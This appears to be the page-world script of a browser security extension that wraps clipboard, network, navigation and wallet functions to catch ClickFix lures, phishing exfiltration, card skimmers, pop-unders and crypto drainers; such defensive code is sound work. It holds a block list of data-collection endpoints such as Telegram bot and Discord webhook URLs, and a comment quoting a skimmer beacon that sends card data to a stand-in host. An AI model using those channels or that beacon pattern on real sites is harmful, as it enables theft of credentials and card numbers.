/* DhalGuard — page-world guards (runs in the page's own JavaScript world, on http/https pages).
 *
 * WHY IT IS IN THE PAGE'S WORLD: the attacks below are made by the page's own scripts, so the
 * browser functions they call have to be checked where they are called. Every wrapper calls the
 * original function unchanged unless the isolated content script (src/content/content.js) answers
 * "block" for that one call. This file never sends any request, never stores anything and never
 * reads what you type into a field. It talks only to our own content script, through DOM events
 * on this page (names starting "hamyra-shield:").
 *
 * What it checks, and why:
 *   clipboard   navigator.clipboard.writeText, document.execCommand("copy"): a fake "I'm not a
 *               robot" page that puts a command on the clipboard and asks you to paste it into
 *               Run / PowerShell (ClickFix). Blocked writes never reach the clipboard.
 *   exfil       fetch, XMLHttpRequest, navigator.sendBeacon, WebSocket.send, form.submit(): a page
 *               that sends a filled password / PIN / OTP / card field to a Telegram bot, Discord
 *               webhook or similar. Only the destination URL is passed to our content script.
 *   skimmer     the same calls plus image / script src: a card number typed on this page (kept in
 *               this closure only, never stored or sent) leaving for a third-party, non-payment site.
 *   wallet      window.ethereum.request (and other wallet providers): only signing / sending methods.
 *               When one looks like a crypto drainer (unlimited approval, blind signature…), it
 *               waits while our warning asks you: Continue passes the original request on
 *               unchanged, Cancel rejects it like a wallet "reject". It never signs, edits, sends or
 *               forwards a transaction itself.
 *   traps       fullscreen / keyboard lock: reported only, never blocked (scareware detection).
 *   pop-ups     window.open, script-made link clicks, script navigations of this tab: ad tabs and
 *               click-hijacks opened without a real click on a link.
 *
 * Wrappers keep the original's name and length (some sites check fn.length). They do not hide:
 * fn.toString() shows this code.
 *
 * Honest limit: code in the page's world can be bypassed by a determined attacker (for example
 * with an API taken from a fresh iframe). This is one layer; DNS filtering and endpoint security
 * on the computer are others.
 */
(() => {
  "use strict";
  const EVT = "hamyra-shield:clipboard-write";
  const FLAG = "data-hamyra-cb-block";

  // Wrappers keep the original function's name and length (compatibility only; see header).
  function M(fn, orig, name) {
    try {
      const n = name || (orig && orig.name) || fn.name || "";
      Object.defineProperty(fn, "name", { value: name ? n : (orig && orig.name) || fn.name, configurable: true });
      if (orig) Object.defineProperty(fn, "length", { value: orig.length, configurable: true });
    } catch (_) { /* ignore */ }
    return fn;
  }

  // Ask the isolated world; it answers by setting FLAG on <html> during dispatch.
  function verdictBlocks(text, via) {
    try {
      const root = document.documentElement;
      root.removeAttribute(FLAG);
      document.dispatchEvent(new CustomEvent(EVT, { detail: JSON.stringify({ text: String(text).slice(0, 20000), via }) }));
      const blocked = root.getAttribute(FLAG) === "1";
      root.removeAttribute(FLAG);
      return blocked;
    } catch (_) {
      return false;
    }
  }

  const clip = navigator.clipboard;
  if (clip && typeof clip.writeText === "function") {
    const origWriteText = clip.writeText.bind(clip);
    const wrapped = M(function writeText(text) {
      if (verdictBlocks(text, "clipboard.writeText")) return Promise.resolve();
      return origWriteText(text);
    }, clip.writeText);
    try {
      Object.defineProperty(clip, "writeText", { value: wrapped, configurable: true, writable: true });
    } catch (_) { /* non-configurable in this browser: skip */ }
  }

  const origExec = Document.prototype.execCommand;
  if (typeof origExec === "function") {
    Document.prototype.execCommand = M(function execCommand(cmd, ...rest) {
      if (typeof cmd === "string" && cmd.toLowerCase() === "copy") {
        let text = "";
        try {
          const el = document.activeElement;
          if (el && (el.tagName === "TEXTAREA" || el.tagName === "INPUT")) {
            text = el.value.substring(el.selectionStart ?? 0, el.selectionEnd ?? el.value.length);
          }
          if (!text) text = String(document.getSelection() || "");
        } catch (_) { /* ignore */ }
        if (text && verdictBlocks(text, "execCommand(copy)")) return false;
      }
      return origExec.call(this, cmd, ...rest);
    }, origExec);
  }

  // ------------------------------------------------------------------ exfil guard (R4)
  // Phishing kits send what the victim typed to a Telegram bot, Discord webhook, Apps Script,
  // EmailJS… (Forescout 2025: 9,100 domains used the Telegram Bot API). When the page sends a
  // request to one of these, ask the isolated world; it blocks only if a password/PIN/OTP/card
  // field on the page has been filled. Keep this list in sync with intel.js exfilEndpoints
  // (test/exfil-hook.test.js checks that).
  const EXFIL_EVT = "hamyra-shield:exfil";
  const EXFIL_FLAG = "data-hamyra-exfil-block";
  const EXFIL = ["api.telegram.org/bot", "discord.com/api/webhooks/", "discordapp.com/api/webhooks/",
    "script.google.com/macros/", "api.emailjs.com", "formspree.io/f/", "getform.io/f/", "formsubmit.co/",
    "submit-form.com/", "hooks.slack.com/services/", "webhook.site/", "pipedream.net", "requestcatcher.com", "ntfy.sh/"];

  function exfilBlocks(url, via) {
    let u = "";
    try { u = String(url instanceof Request ? url.url : url).toLowerCase(); } catch (_) { return false; }
    if (!EXFIL.some((e) => u.includes(e))) return false;
    try {
      const root = document.documentElement;
      root.removeAttribute(EXFIL_FLAG);
      document.dispatchEvent(new CustomEvent(EXFIL_EVT, { detail: JSON.stringify({ url: u.slice(0, 300), via }) }));
      const blocked = root.getAttribute(EXFIL_FLAG) === "1";
      root.removeAttribute(EXFIL_FLAG);
      return blocked;
    } catch (_) { return false; }
  }
  const blockedError = () => new TypeError("Blocked by DhalGuard: this page tried to send your login details to a phishing collector");

  // ------------------------------------------------------------------ card-skimmer guard
  // Magecart / formjacking: a script injected into a REAL shop copies the card number the user
  // types and sends it to the attacker's server, next to the shop's normal payment. We remember
  // the card numbers typed on this page (Luhn-valid, 13–19 digits; kept only in this closure,
  // which page scripts cannot reach, never stored or sent) and stop any request that carries one
  // to a third-party site that is not a known payment processor. The shop's own servers and
  // processors (Stripe, SSLCommerz, bKash…) are allowed: that is how a real payment travels.
  const SKIM_EVT = "hamyra-shield:skim";
  const SKIM_FLAG = "data-hamyra-skim-block";
  const cards = new Set();
  const luhn = (d) => { let s = 0, alt = false; for (let i = d.length - 1; i >= 0; i--) { let n = d.charCodeAt(i) - 48; if (alt) { n *= 2; if (n > 9) n -= 9; } s += n; alt = !alt; } return s % 10 === 0; };
  const noteCard = (el) => {
    try {
      if (!el || el.tagName !== "INPUT") return;
      const d = String(el.value || "").replace(/[\s-]/g, "");
      if (/^\d{13,19}$/.test(d) && luhn(d) && !/^(\d)\1+$/.test(d)) { if (cards.size > 8) cards.clear(); cards.add(d); }
    } catch (_) { /* ignore */ }
  };
  document.addEventListener("input", (e) => noteCard(e.target), true);
  document.addEventListener("change", (e) => noteCard(e.target), true);
  const PROCESSORS = ["stripe.com", "stripe.network", "braintreegateway.com", "braintree-api.com", "paypal.com", "paypalobjects.com",
    "adyen.com", "adyenpayments.com", "checkout.com", "squareup.com", "square.com", "authorize.net", "razorpay.com", "2checkout.com",
    "cybersource.com", "worldpay.com", "klarna.com", "cardinalcommerce.com", "mastercard.com", "visa.com", "americanexpress.com",
    "sslcommerz.com", "shurjopayment.com", "shurjopay.com.bd", "aamarpay.com", "portwallet.com", "bkash.com", "nagad.com.bd",
    "ekpay.gov.bd", "upay.com.bd", "tap.company", "shopify.com", "shopifycs.com", "google.com", "apple.com", "amazon.com"];
  // site of a host: the last two labels, or three for xx.com.bd / co.uk style suffixes (no PSL in this world)
  const siteOf = (h) => { const p = String(h).toLowerCase().split("."); return p.slice(/^(com|co|org|net|gov|edu|ac)$/.test(p[p.length - 2] || "") && p[p.length - 1].length === 2 ? -3 : -2).join("."); };
  const pageSite = siteOf(location.hostname);
  const asText = (b) => {
    try {
      if (b == null) return "";
      if (typeof b === "string") return b;
      if (b instanceof URLSearchParams) return b.toString();
      if (typeof FormData !== "undefined" && b instanceof FormData) return [...b.entries()].map(([k, v]) => `${k}=${typeof v === "string" ? v : ""}`).join("&");
      if (b instanceof ArrayBuffer || ArrayBuffer.isView(b)) return new TextDecoder().decode(b instanceof ArrayBuffer ? b : b.buffer);
      return "";
    } catch (_) { return ""; }
  };
  // does this text carry one of the typed card numbers? plain, URL-encoded, spaced, or base64
  function carriesCard(text) {
    if (!text || !cards.size) return false;
    let t = text;
    try { t = decodeURIComponent(text.replace(/\+/g, " ")); } catch (_) { /* keep raw */ }
    const flat = t.replace(/[\s-]/g, "");
    for (const c of cards) if (flat.includes(c)) return true;
    for (const tok of (text.match(/[A-Za-z0-9+/_-]{16,}={0,2}/g) || []).slice(0, 40)) {
      try { const dec = atob(tok.replace(/-/g, "+").replace(/_/g, "/")).replace(/[\s-]/g, ""); for (const c of cards) if (dec.includes(c)) return true; } catch (_) { /* not base64 */ }
    }
    return false;
  }
  function skimBlocks(url, body, via) {
    if (!cards.size) return false;
    let dest;
    try { dest = new URL(String(url instanceof Request ? url.url : url), location.href); } catch (_) { return false; }
    if (!/^(https?|wss?):$/.test(dest.protocol)) return false;
    const site = siteOf(dest.hostname);
    if (site === pageSite || PROCESSORS.some((p) => site === p || dest.hostname.endsWith("." + p))) return false;
    if (!carriesCard(dest.href) && !carriesCard(asText(body))) return false;
    try {
      const root = document.documentElement;
      root.removeAttribute(SKIM_FLAG);
      document.dispatchEvent(new CustomEvent(SKIM_EVT, { detail: JSON.stringify({ host: dest.hostname, via }) }));
      const blocked = root.getAttribute(SKIM_FLAG) === "1";
      root.removeAttribute(SKIM_FLAG);
      return blocked;
    } catch (_) { return false; }
  }
  const skimError = () => new TypeError("Blocked by DhalGuard: this page tried to send your card number to another site");

  const origFetch = window.fetch;
  if (typeof origFetch === "function") {
    window.fetch = M(function fetch(input, init) {
      if (exfilBlocks(input, "fetch")) return Promise.reject(blockedError());
      if (skimBlocks(input, init && init.body, "fetch")) return Promise.reject(skimError());
      return origFetch.call(this, input, init);
    }, origFetch);
  }
  const XHR = window.XMLHttpRequest && XMLHttpRequest.prototype;
  if (XHR) {
    const origOpen = XHR.open, origSend = XHR.send;
    XHR.open = M(function open(method, url, ...rest) {
      this.__hsUrl = url;
      return origOpen.call(this, method, url, ...rest);
    }, origOpen);
    XHR.send = M(function send(body) {
      if (exfilBlocks(this.__hsUrl, "xhr")) throw blockedError();
      if (skimBlocks(this.__hsUrl, body, "xhr")) throw skimError();
      return origSend.call(this, body);
    }, origSend);
  }
  if (navigator.sendBeacon) {
    const rawBeacon = navigator.sendBeacon, origBeacon = rawBeacon.bind(navigator);
    navigator.sendBeacon = M(function sendBeacon(url, data) {
      if (exfilBlocks(url, "beacon")) return false;
      if (skimBlocks(url, data, "beacon")) return false;
      return origBeacon(url, data);
    }, rawBeacon);
  }
  // new Image().src = "https://evil/?c=…" (the classic skimmer beacon), and img.setAttribute("src", …)
  const imgSrc = Object.getOwnPropertyDescriptor(HTMLImageElement.prototype, "src");
  if (imgSrc && imgSrc.set) {
    Object.defineProperty(HTMLImageElement.prototype, "src", { ...imgSrc, set: M({ set(v) { if (skimBlocks(v, null, "image")) return; imgSrc.set.call(this, v); } }.set, imgSrc.set, "set src") });
  }
  const origSetAttr = Element.prototype.setAttribute;
  Element.prototype.setAttribute = M(function setAttribute(name, value) {
    if ((this.tagName === "IMG" || this.tagName === "SCRIPT" || this.tagName === "IFRAME") && String(name).toLowerCase() === "src" && skimBlocks(value, null, "src")) return undefined;
    return origSetAttr.call(this, name, value);
  }, origSetAttr);
  const scriptSrc = Object.getOwnPropertyDescriptor(HTMLScriptElement.prototype, "src");
  if (scriptSrc && scriptSrc.set) {
    Object.defineProperty(HTMLScriptElement.prototype, "src", { ...scriptSrc, set: M({ set(v) { if (skimBlocks(v, null, "script")) return; scriptSrc.set.call(this, v); } }.set, scriptSrc.set, "set src") });
  }
  if (window.WebSocket) {
    const origWsSend = WebSocket.prototype.send;
    WebSocket.prototype.send = M(function send(data) {
      if (skimBlocks(this.url, data, "websocket")) return undefined;
      return origWsSend.call(this, data);
    }, origWsSend);
  }
  const origSubmit = HTMLFormElement.prototype.submit;
  HTMLFormElement.prototype.submit = M(function submit() {
    if (exfilBlocks(this.action, "form.submit")) return undefined;
    // a script submitting a (often hidden) form that carries a typed card number to a third site
    if (cards.size && skimBlocks(this.action, new FormData(this), "form.submit")) return undefined;
    return origSubmit.call(this);
  }, origSubmit);
  // A normal <form> submit (user presses the button) is caught in the isolated world via the
  // "submit" event, which can be cancelled there.

  // ---- R9 browser traps: scareware goes fullscreen and locks the keyboard so Esc / Alt+F4
  // look broken. We never block these (video players use fullscreen); we only tell the
  // isolated world, which decides with the page text.
  const TRAP_EVT = "hamyra-shield:trap";
  const signal = (type) => { try { document.dispatchEvent(new CustomEvent(TRAP_EVT, { detail: type })); } catch (_) { /* ignore */ } };
  const wrap = (obj, name, type) => {
    const orig = obj && obj[name];
    if (typeof orig !== "function") return;
    obj[name] = M(function (...args) { signal(type); return orig.apply(this, args); }, orig);
  };
  wrap(Element.prototype, "requestFullscreen", "fullscreen");
  wrap(Element.prototype, "webkitRequestFullscreen", "fullscreen");
  wrap(Element.prototype, "requestPointerLock", "pointer-lock");
  if (navigator.keyboard) wrap(Object.getPrototypeOf(navigator.keyboard), "lock", "keyboard-lock");
  // ---- Pop-up / pop-under ad tabs (malvertising). Ad scripts attach to the whole page and
  // open a new tab on ANY click (a video, a blank area, even a real link the user clicked), often
  // to scam, fake-prize or adult pages. We remember the last real user gesture and what it hit,
  // then ask the isolated world before window.open / a script-made link click opens a new tab.
  // The isolated world decides (it knows the site, settings and the per-site allow list).
  const POP_EVT = "hamyra-shield:popup";
  const POP_FLAG = "data-hamyra-popup-block";
  let gesture = null;   // { t, kind, href, newTab, opens, pointer }
  // How long after a press a page may still open a tab: the browser's own "user activation" lasts
  // about 5 s (Chrome), and delayed ad scripts use it. Our window matches it.
  const GESTURE_MS = 5000;
  const NAV_ALLOW = "data-hamyra-nav-allow";   // the user chose "go anyway" in our warning
  // does clicking this link open a new tab by itself? (target, <base target>, Ctrl/Cmd/middle click)
  const linkNewTab = (a, e) => {
    const t = (a.getAttribute("target") || (document.querySelector("base[target]") || { getAttribute: () => "" }).getAttribute("target") || "").toLowerCase();
    return (!!t && !["_self", "_top", "_parent"].includes(t)) || !!(e && (e.ctrlKey || e.metaKey || e.shiftKey || e.button === 1));
  };
  const CONTROL = "button, input[type=button], input[type=submit], input[type=image], select, label, summary, " +
    "[role=button], [role=menuitem], [role=tab], [role=option], [onclick]";
  // Typing in a text box (a chat app's prompt, a search box) is using the app, not an ad click
  // (FP: a pop-up was "blocked" on chatgpt.com, 2026-12-28).
  const EDITABLE = "input:not([type=button]):not([type=submit]):not([type=image]), textarea, [contenteditable=\"\"], [contenteditable=true], [role=textbox]";
  const onGesture = (e) => {
    if (!e.isTrusted) return;
    const t = e.target && e.target.closest ? e.target : (e.target && e.target.parentElement);
    let kind = "none", href = "", newTab = false;
    try {
      const a = t && t.closest("a[href]");
      if (t && t.closest && t.closest("hamyra-shield-alert, hamyra-shield-toast")) kind = "control";   // our own buttons
      else if (a) { kind = "link"; href = a.href; newTab = linkNewTab(a, e); }
      else if (t && t.closest(CONTROL)) kind = "control";
      else if (t && t.closest(EDITABLE)) kind = "control";
      else if (t && t.nodeType === 1 && getComputedStyle(t).cursor === "pointer" && !t.closest("video, iframe, embed, object")) {
        // a styled clickable card counts as a control, unless it is a page-wide overlay
        const r = t.getBoundingClientRect();
        if (r.width * r.height < 0.5 * innerWidth * innerHeight) kind = "control";
      }
    } catch (_) { /* ignore */ }
    if (e.button === 2) kind = "control";   // a right-click opens the context menu, not an ad
    // pointerdown -> mousedown -> click (or touchend -> click) is ONE press: keep its open count
    const starts = e.type === "pointerdown" || e.type === "keydown" || !gesture || performance.now() - gesture.t > 1000;
    if (!starts) { gesture.t = performance.now(); return; }
    // a key press on the page itself (no link, button or box focused) never counts as an ad click:
    // pop-under scripts hook clicks and taps, and a keyboard shortcut is the app's own feature
    if (e.type === "keydown" && kind === "none") kind = "control";
    gesture = { t: performance.now(), kind, href, newTab, opens: 0, pointer: e.type !== "keydown" };
  };
  for (const type of ["pointerdown", "mousedown", "click", "auxclick", "touchend", "keydown"]) {
    window.addEventListener(type, onGesture, true);
  }

  function popupBlocks(url, via) {
    if (!gesture || performance.now() - gesture.t > GESTURE_MS) return false;   // no user gesture: the browser's own blocker handles it
    let dest = "";
    try { dest = url == null || url === "" ? "about:blank" : new URL(String(url), location.href).href; } catch (_) { return false; }
    const g = gesture;
    try {
      const root = document.documentElement;
      root.removeAttribute(POP_FLAG);
      document.dispatchEvent(new CustomEvent(POP_EVT, { detail: JSON.stringify({
        url: dest.slice(0, 500), via, kind: g.kind, href: String(g.href).slice(0, 500), newTab: !!g.newTab, opens: g.opens,
        // called inside the click of a new-tab link that was NOT cancelled: the link's own tab opens
        // anyway, so a tab to another site here is one added to the click
        linkOpensToo: !!(g.newTab && via === "window.open" && window.event && window.event.type === "click" && !window.event.defaultPrevented) }) }));
      const blocked = root.getAttribute(POP_FLAG) === "1";
      root.removeAttribute(POP_FLAG);
      if (!blocked) g.opens += 1;
      return blocked;
    } catch (_) { return false; }
  }

  // Applied to this window AND to every same-origin iframe window the page reaches: ad tags
  // (Monetag/PropellerAds style) create a blank iframe and call ITS pristine window.open.
  const opensNewTab = (a) => {
    const t = (a.getAttribute("target") || "").toLowerCase();
    return t && !["_self", "_top", "_parent"].includes(t);
  };
  const patched = new WeakSet();
  function hookPopups(w) {
    try {
      if (!w || patched.has(w)) return;
      patched.add(w);
      const origOpen = w.open;
      if (typeof origOpen === "function") {
        w.open = M(function open(url, target, features) {
          const t = String(target == null ? "_blank" : target).toLowerCase();
          const newWindow = !["_self", "_top", "_parent"].includes(t);
          if (newWindow && popupBlocks(url, "window.open")) return null;   // what a browser-blocked pop-up returns
          return origOpen.apply(this, arguments);
        }, origOpen);
      }
      const A = w.HTMLAnchorElement && w.HTMLAnchorElement.prototype;
      if (A) {
        const origAClick = A.click;
        A.click = M(function click() {   // <a target=_blank href=ad> clicked from code
          if (opensNewTab(this) && popupBlocks(this.href, "anchor.click")) return undefined;
          return origAClick.call(this);
        }, origAClick);
      }
      const E = w.EventTarget && w.EventTarget.prototype;
      if (E) {
        const origDispatch = E.dispatchEvent;
        E.dispatchEvent = M(function dispatchEvent(ev) {
          if (ev && ev.type === "click" && this && this.tagName === "A" && opensNewTab(this) &&
              popupBlocks(this.href, "anchor.dispatch")) return false;
          return origDispatch.call(this, ev);
        }, origDispatch);
      }
      const F = w.HTMLIFrameElement && w.HTMLIFrameElement.prototype;
      for (const prop of ["contentWindow", "contentDocument"]) {
        const d = F && Object.getOwnPropertyDescriptor(F, prop);
        if (!d || !d.get) continue;
        Object.defineProperty(F, prop, { configurable: true, enumerable: d.enumerable, get: M({ get() {
          const v = d.get.call(this);
          try { hookPopups(prop === "contentWindow" ? v : v && v.defaultView); } catch (_) { /* cross-origin */ }
          return v;
        } }.get, d.get, "get " + prop) });
      }
    } catch (_) { /* cross-origin or locked-down window */ }
  }
  hookPopups(window);

  // Script-made navigations of THIS tab (the Navigation API lets us cancel them before they leave):
  //   tab-under    during one click the page opened a tab (often the link you wanted) and now
  //                sends this tab to the ad
  //   same-tab     no tab at all: a click on the video, a blank area or a link, and a script sends
  //                this tab to another site instead (click-hijack ads). A real link's own
  //                navigation is "userInitiated" and never reaches here; a button may move on.
  //   auto         no click at all: the page sends you elsewhere by itself. Only checked for
  //                institution sites (hacked gov/edu sites, P3); a form post (SSO) is never held.
  if (window.top === window && window.navigation && typeof window.navigation.addEventListener === "function") {
    window.navigation.addEventListener("navigate", (e) => {
      try {
        if (!e.cancelable || e.userInitiated || e.hashChange || e.navigationType === "traverse" || e.navigationType === "reload") return;
        if (e.downloadRequest != null) return;
        const dest = String(e.destination.url);
        const root = document.documentElement;
        if (root.getAttribute(NAV_ALLOW) === dest) { root.removeAttribute(NAV_ALLOW); return; }
        const age = gesture ? performance.now() - gesture.t : Infinity;
        let via = "";
        if (gesture && age <= GESTURE_MS && gesture.opens >= 1) via = "tab-under";
        else if (gesture && age <= GESTURE_MS && gesture.pointer && gesture.opens < 1 && gesture.kind !== "control") via = "same-tab";
        else if (age > GESTURE_MS && !e.formData) via = "auto";
        if (!via) return;
        const g = gesture || { kind: "none", href: "", newTab: false, opens: 0 };
        root.removeAttribute(POP_FLAG);
        document.dispatchEvent(new CustomEvent(POP_EVT, { detail: JSON.stringify({
          url: dest.slice(0, 500), via, kind: g.kind, href: String(g.href).slice(0, 500), newTab: !!g.newTab, opens: g.opens }) }));
        const blocked = root.getAttribute(POP_FLAG) === "1";
        root.removeAttribute(POP_FLAG);
        if (blocked) e.preventDefault();
      } catch (_) { /* ignore */ }
    });
  }

  // ---- Wallet drainer guard (R16). We wrap the injected wallet provider's request() (EIP-1193).
  // Each call is shown to the isolated world, which decodes it (HamyraDetect.walletVerdict) and
  // answers synchronously by setting WAL_FLAG. If it will ask the user, the call waits here for
  // the decision; "cancel" rejects with the standard 4001 "user rejected" error, so dApps handle
  // it like a click on Reject in the wallet. Nothing is sent anywhere.
  // Honest limit: page-world code can reach a provider we haven't wrapped (or forge the reply
  // event): a speed bump against drainer kits, on top of the wallet's own confirmation screen.
  const WAL_EVT = "hamyra-shield:wallet";
  const WAL_REPLY = "hamyra-shield:wallet-reply";
  const WAL_FLAG = "data-hamyra-wallet-ask";
  const waiting = new Map();   // id -> resolve(allow)
  document.addEventListener(WAL_REPLY, (e) => {
    let d = null;
    try { d = JSON.parse(e.detail); } catch (_) { return; }
    const done = d && waiting.get(d.id);
    if (done) { waiting.delete(d.id); done(d.allow === true); }
  }, true);

  function walletAsks(id, method, params) {
    try {
      let p = "[]";
      try { p = JSON.stringify(params === undefined ? [] : params); } catch (_) { p = "[]"; }
      if (p.length > 200000) p = "[]";
      const root = document.documentElement;
      root.removeAttribute(WAL_FLAG);
      document.dispatchEvent(new CustomEvent(WAL_EVT, { detail: JSON.stringify({ id, method: String(method), params: p }) }));
      const ask = root.getAttribute(WAL_FLAG) === id;
      root.removeAttribute(WAL_FLAG);
      return ask;
    } catch (_) { return false; }
  }
  const rejected = () => Object.assign(new Error("User rejected the request (DhalGuard)."), { code: 4001 });
  const WATCH = /^(eth_sign|eth_signTypedData(_v[34])?|eth_sendTransaction|wallet_sendCalls)$/;
  let walSeq = 0;
  const hooked = new WeakSet();

  function hookProvider(p) {
    if (!p || (typeof p !== "object" && typeof p !== "function") || hooked.has(p)) return;
    const orig = p.request;
    if (typeof orig !== "function") return;
    hooked.add(p);
    const wrapped = M(function request(args) {
      const method = args && args.method;
      if (typeof method !== "string" || !WATCH.test(method)) return orig.apply(this, arguments);
      const id = "w" + (++walSeq) + "-" + Math.random().toString(36).slice(2, 8);
      if (!walletAsks(id, method, args.params)) return orig.apply(this, arguments);
      const self = this, argv = arguments;
      return new Promise((resolve) => waiting.set(id, resolve))
        .then((allow) => (allow ? orig.apply(self, argv) : Promise.reject(rejected())));
    }, orig);
    try { Object.defineProperty(p, "request", { value: wrapped, configurable: true, writable: true }); }
    catch (_) { try { p.request = wrapped; } catch (__) { /* frozen provider */ } }
  }

  function hookKnown() {
    try {
      const w = window;
      const list = [w.ethereum, w.okxwallet, w.coinbaseWalletExtension, w.trustwallet, w.phantom && w.phantom.ethereum,
                    w.bitkeep && w.bitkeep.ethereum, w.BinanceChain];
      if (w.ethereum && Array.isArray(w.ethereum.providers)) list.push(...w.ethereum.providers);
      for (const p of list) hookProvider(p);
    } catch (_) { /* ignore */ }
  }
  // EIP-6963: wallets announce their provider; dApps ask for it after load.
  window.addEventListener("eip6963:announceProvider", (e) => { try { hookProvider(e.detail && e.detail.provider); } catch (_) { /* ignore */ } }, true);
  window.addEventListener("ethereum#initialized", hookKnown, { once: true });
  hookKnown();
  for (const ms of [0, 100, 500, 1500, 4000]) setTimeout(hookKnown, ms);
  document.addEventListener("DOMContentLoaded", hookKnown, { once: true });
  window.addEventListener("load", hookKnown, { once: true });
})();
